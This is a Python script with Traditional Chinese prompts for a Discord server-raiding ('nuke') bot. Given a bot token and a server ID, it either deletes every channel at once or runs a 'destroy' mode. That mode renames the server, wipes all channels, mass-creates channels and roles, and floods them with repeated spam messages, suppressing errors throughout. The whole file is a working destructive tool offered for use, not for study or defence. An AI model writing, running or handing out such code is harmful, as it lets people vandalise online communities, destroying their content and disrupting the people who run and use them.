import discord
import asyncio
import os
import time
import sys
from discord.ext import commands

# 初始化控制台：確保繁體中文與 ASCII 不會亂碼
def init_console():
    if sys.platform == "win32":
        os.system('chcp 65001 > nul')

def clear():
    os.system('cls' if os.name == 'nt' else 'clear')

# 第一階段：載入動畫 (10% - 100%)
def loading_animation():
    progress = ["10%", "40%", "70%", "90%", "100%"]
    for p in progress:
        clear()
        print(f"\n正在載入 {p}")
        time.sleep(0.4)
    time.sleep(0.5)

# 顯示主面板 Logo 與功能清單
def show_panel():
    clear()
    logo = r"""
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢤⣶⣄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣀⣤⡾⠿⢿⡀⠀⠀⠀⠀⣠⣶⣿⣷⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⢀⣴⣦⣴⣿⡋⠀⠀⠈⢳⡄⠀⢠⣾⣿⠁⠈⣿⡆⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⣰⣿⣿⠿⠛⠉⠉⠁⠀⠀⠀⠹⡄⣿⣿⣿⠀⠀⢹⡇⠀⠀⠀
⠀⠀⠀⠀⠀⣠⣾⡿⠋⠁⠀⠀⠀⠀⠀⠀⠀⠀⣰⣏⢻⣿⣿⡆⠀⠸⣿⠀⠀⠀
⠀⠀⠀⢀⣴⠟⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⣾⣿⣿⣆⠹⣿⣷⠀⢘⣿⠀⠀⠀
⠀⠀⢀⡾⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢰⣿⣿⠋⠉⠛⠂⠹⠿⣲⣿⣿⣧⠀⠀
⠀⢠⠏⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣤⣿⣿⣿⣷⣾⣿⡇⢀⠀⣼⣿⣿⣿⣧⠀
⠰⠃⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⠀⡘⢿⣿⣿⣿⠀
⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠀⣷⡈⠿⢿⣿⡆
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⠛⠁⢙⠛⣿⣿⣿⣿⡟⠀⡿⠀⠀⢀⣿⡇
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠘⣶⣤⣉⣛⠻⠇⢠⣿⣾⣿⡄⢻⡇
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣿⣿⣿⣿⣦⣤⣾⣿⣿⣿⣿⣆⠁
    """
    print(logo)
    print(" 1.自動刪除全部的頻道")
    print(" 2.自動摧毀群組")
    print("-" * 50)

# --- 啟動與執行流程 ---

init_console()
loading_animation()
clear()

# 第二階段：輸入 Token
token = input("請輸入你的機器人token : ")

# 設定 Bot 權限
intents = discord.Intents.all()
bot = commands.Bot(command_prefix=".", intents=intents)

@bot.event
async def on_ready():
    show_panel()
    choice = input("請選擇功能 (1 或 2): ")

    # 功能 1：自動刪除全部頻道
    if choice == "1":
        guild_id = input("請輸入伺服器的ID : ")
        confirm = input("請問是否要刪除全部的頻道 y/n : ")
        
        if confirm.lower() == 'y':
            guild = bot.get_guild(int(guild_id))
            if guild:
                print(f"\n[!] 正在連線: {guild.name}，開始瞬間刪除...")
                # 併發執行刪除請求
                tasks = [channel.delete() for channel in guild.channels]
                await asyncio.gather(*tasks, return_exceptions=True)
                print("[+] 所有頻道已瞬間清除。")
            else:
                print("[-] 錯誤：找不到該伺服器 ID，請確認機器人已在該群組。")
        else:
            print("[-] 已取消操作。")

    # 功能 2：自動摧毀群組 (轟炸模式)
    elif choice == "2":
        # 按照需求順序輸入所有參數
        new_name = input("請輸入你要更改的伺服器名字 : ")
        new_icon = input("請輸入你要更改的伺服器頭像 : ")
        chan_name = input("請輸入你要的頻道名字 : ")
        chan_count = int(input("請輸入你要創建多少個頻道 : "))
        spam_msg = input("請輸入你要發送的訊息 : ")
        msg_count = int(input("請輸入你要發送幾個訊息 : "))
        role_name = input("請輸入你要什麼身份組名字 : ")
        role_count = int(input("請輸入你要創建多少個身份組 : "))
        guild_id = input("請輸入伺服器的ID : ")

        guild = bot.get_guild(int(guild_id))
        if guild:
            print(f"\n[!] 啟動摧毀模式: {guild.name}...")
            
            # 1. 修改伺服器名稱
            try: await guild.edit(name=new_name)
            except: pass

            # 2. 瞬間清除所有頻道
            print("[!] 正在清除舊頻道...")
            del_tasks = [c.delete() for c in guild.channels]
            await asyncio.gather(*del_tasks, return_exceptions=True)

            # 3. 瞬間創建新頻道與身份組
            print("[!] 正在同步創建頻道與身份組...")
            create_chan_tasks = [guild.create_text_channel(chan_name) for _ in range(chan_count)]
            create_role_tasks = [guild.create_role(name=role_name) for _ in range(role_count)]
            
            results = await asyncio.gather(*(create_chan_tasks + create_role_tasks), return_exceptions=True)

            # 4. 訊息轟炸 (對新創建的頻道同時發送)
            print(f"[!] 正在對新頻道發送轟炸訊息...")
            spam_tasks = []
            for item in results:
                if isinstance(item, discord.TextChannel):
                    for _ in range(msg_count):
                        spam_tasks.append(item.send(spam_msg))
            
            await asyncio.gather(*spam_tasks, return_exceptions=True)
            print("[+] 轟炸操作全部完成。")
        else:
            print("[-] 錯誤：找不到該伺服器 ID。")

    print("\n[!] 任務完成，機器人即將關閉...")
    await bot.close()

# 啟動機器人
try:
    bot.run(token)
except Exception as e:
    print(f"\n[錯誤] 無法啟動機器人：{e}")
    input("\n請按 Enter 鍵結束程式...")
